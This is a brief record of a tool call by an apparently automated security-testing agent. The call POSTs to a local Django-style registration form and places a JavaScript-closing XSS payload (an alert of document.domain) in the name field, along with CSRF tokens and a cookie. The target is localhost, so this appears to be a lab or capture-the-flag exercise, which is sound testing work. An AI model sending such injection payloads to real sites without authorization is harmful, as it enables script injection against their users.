# Action Call Record

## Action

- Name: directly_call_tool
- Human Readable Thought: 

## Params

```json
{"@action":"directly_call_tool","directly_call_expectations":"~8s, 提交step1表单注入JS闭合payload并跟随重定向到step2获取新CSRF","directly_call_identifier":"submit_step1_xss_js_close","directly_call_tool_name":"do_http_request","directly_call_tool_params":{"headers":"Cookie: csrftoken=TF4mNF2oZLe6g0GE31D79KFJ4uYmRtUW","https":"auto","keyword":"csrfmiddlewaretoken","method":"POST","post-params":"csrfmiddlewaretoken=uwq2f3Rkx4TRNNHIIhzCSmNcnknSr70kd1keSyJymFXNTDdcB82zRWiLhEb48qK6\u0026name=test%22%3Balert(document.domain)%3B%2F%2F\u0026password=SecurePass123!","redirect-times":1,"regexp-match":"csrfmiddlewaretoken|Step 2|sessionid","show-request":"yes","timeout":15,"url":"http://127.0.0.1:32790/accounts/register/step1/"},"next_movements":[{"id":"submit_step1_xss_payload","op":"doing"}]}
```

